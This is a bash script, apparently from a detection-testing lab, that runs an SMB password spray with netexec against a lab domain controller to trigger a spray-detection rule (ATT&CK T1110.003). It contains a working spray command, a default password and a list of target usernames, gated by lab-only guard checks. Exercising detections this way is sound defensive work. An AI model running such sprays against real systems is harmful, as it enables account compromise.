#!/usr/bin/env bash
# Scenario 04 - SMB password spray against the domain controller dc01.
# ATT&CK: T1110.003 (Password Spraying). Should fire MS-006 (one source IP fails
# logon for >=10 DISTINCT users). One common password is tried against every user;
# jlee's real password IS that spray password, so one logon also succeeds (4624).
HERE="$(cd "$(dirname "$0")" && pwd)"; . "$HERE/_lab_guard.sh"
assert_on_kali
TARGET="${1:-$DC01}"; require_lab_target "$TARGET"

# The sprayed password comes from lab/.env (SPRAY_PASSWORD). Passed in as $SPRAY_PW
# by the host runner; falls back to the lab default for a manual run.
SPRAY_PW="${SPRAY_PW:-Winter2026!}"

USERS=$(mktemp)
printf '%s\n' aturner bnguyen cpatel dgarcia emiller fkhan gwilson hlopez \
  ijohnson jlee kmartin lbrown mdavis nclark owright > "$USERS"

banner "netexec SMB spray of $TARGET: '$SPRAY_PW' x $(wc -l < "$USERS") users"
# --continue-on-success so it tries every user even after jlee works (more 4625s);
# netexec marks a hit with [+]. One common password, so no account lockout.
NXC=$(command -v netexec || command -v nxc || command -v crackmapexec)
"$NXC" smb "$TARGET" -u "$USERS" -p "$SPRAY_PW" --continue-on-success 2>&1 | grep -E '\[\+\]|\[-\]' || true
rm -f "$USERS"
banner "done - check MS-006 (spray); the [+] line is the compromised account"
